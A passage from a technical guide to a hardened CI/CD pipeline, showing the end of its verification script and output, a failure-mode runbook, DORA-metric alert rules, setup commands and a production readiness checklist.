    check("deploy frequency = 8 successful / 30 days", abs(freq - 0.27) < 0.01, f"{freq}/day")
    check("lead time p50 = 5.5 h", abs(lead - 5.5) < 0.01, f"{lead} h")
    check("change failure rate = (2 rollbacks + 1 incident) / 10 = 30%", cfr == 30.0, f"{cfr}%")
    check("time to restore p50 = 45 min", abs(mttr - 45) < 0.01, f"{mttr} min")


if __name__ == "__main__":
    print("🧪 CI/CD pipeline verification suite")
    test_shipped_pipeline()
    test_rules_fire()
    test_no_false_positives()
    test_trigger_shapes()
    test_cli_exit_codes()
    if os.getenv("DATABASE_URL"):
        test_dora(os.environ["DATABASE_URL"])
    print(f"\n✅ All {len(PASSED)} checks passed.")
```

Verified output (`docker compose --profile verify up pipeline-verify`):

```text
▶ 1. Shipped workflows
  ✔ shipped workflows (pipeline.yml, preview.yml) pass every rule
▶ 2. Each rule catches its vulnerability      (10 rules)
▶ 3. Safe patterns pass                        (7 near-misses, no false positives)
▶ 4. Trigger parsing                           (on: as key, string and list)
▶ 5. CLI exit codes
▶ 6. DORA metrics view
  ✔ deploy frequency = 8 successful / 30 days - 0.27/day
  ✔ lead time p50 = 5.5 h - 5.5 h
  ✔ change failure rate = (2 rollbacks + 1 incident) / 10 = 30% - 30.0%
  ✔ time to restore p50 = 45 min - 45.0 min
✅ All 27 checks passed.

actionlint 1.7.7 (with ShellCheck): pipeline.yml, preview.yml -> no findings
```

---

## 10. Failure Modes & Runbook

| Failure Mode | Symptom | Cause | Mitigation & Runbook |
| :--- | :--- | :--- | :--- |
| **1. Compromised action version** | Advisory for an action you use | Upstream maintainer account compromised | SHA pins mean you run only reviewed code. Check whether your pinned SHA is affected, and bump through a reviewed PR. |
| **2. Trivy blocks a release** | Build fails on a new CVE | A fixable vulnerability in the base image or a dependency | Rebuild on a patched base or bump the dependency. For an urgent ship, accept the risk in `.trivyignore` with an expiry date and a ticket. |
| **3. Signature verification fails** | Production job fails at `cosign verify` | Image not built by this workflow, or the identity regexp is wrong | Never skip verification. Check that the digest came from `needs.build.outputs.digest`. |
| **4. Deploy stuck waiting** | Production job pending | Waiting for required reviewers | Expected. Reviewers get a notification. Set a wait timer and branch rules on the environment. |
| **5. Smoke test fails in production** | Job fails, rollback ran | Release broke something staging didn't catch | The rollback ran automatically. Record the deployment as `rolled_back` (it counts towards change failure rate) and add the missing staging check. |
| **6. Slow builds** | PR feedback over 10 min | Cache misses | Order Dockerfile layers by change frequency, and use the `gha` cache scope per branch. |
| **7. Secret exposed in logs** | Token visible in output | Script echoes a variable | GitHub masks registered secrets, but derived values aren't masked. Use `::add-mask::`, and never `set -x` in steps that handle secrets. |

---

## 11. Alert Rules

Export the `dora_metrics` view with a postgres_exporter custom query (`pg_dora_*` gauges), then alert on trends:

```yaml
groups:
  - name: delivery_alerts
    rules:
      - alert: ChangeFailureRateHigh
        expr: pg_dora_change_failure_pct > 15
        for: 1d
        labels:
          severity: warning
        annotations:
          summary: "{{ $labels.service }}: over 15% of production deploys failed or caused incidents (30 days)"
          description: "Review recent rollbacks. Add the missing tests or staging checks before shipping faster."

      - alert: LeadTimeRegressed
        expr: pg_dora_lead_time_hours_p50 > 48
        for: 1d
        labels:
          severity: info
        annotations:
          summary: "{{ $labels.service }}: median commit-to-production time above 2 days"
          description: "Look for long approval waits, flaky tests or large batches."
```

---

## 12. Scaffold & Run

```bash
npx software-blueprints add devops-cicd-pipeline
cd blueprints/devops-cicd-pipeline
pip install -r requirements.txt

python ci/pipeline_lint.py .github/workflows    # 0 errors
python chaos-test.py                           # 23 offline checks
docker compose --profile lint run --rm actionlint
docker compose --profile verify up --exit-code-from pipeline-verify pipeline-verify

# Lint your own repository's workflows:
python ci/pipeline_lint.py /path/to/your/repo/.github/workflows
```

---

## 13. Production Checklist

<ReadinessChecklist initialPresetId="all" />

- [x] **Every action pinned to a commit SHA**, with versions in comments.
- [x] **Least-privilege `permissions`**, widened per job.
- [x] **No stored registry or cloud keys**: `GITHUB_TOKEN` and OIDC.
- [x] **SBOM, provenance, vulnerability gate and keyless signature** on every image.
- [x] **Deploy by digest**, signature verified, production behind required reviewers.
- [x] **Policy linter and actionlint** run on every change to the workflows.
- [ ] **Configure the `production` environment** in repository settings: required reviewers, a wait timer, and `main` only.
- [ ] **Enable Dependabot for `github-actions`**, so pinned SHAs stay current.
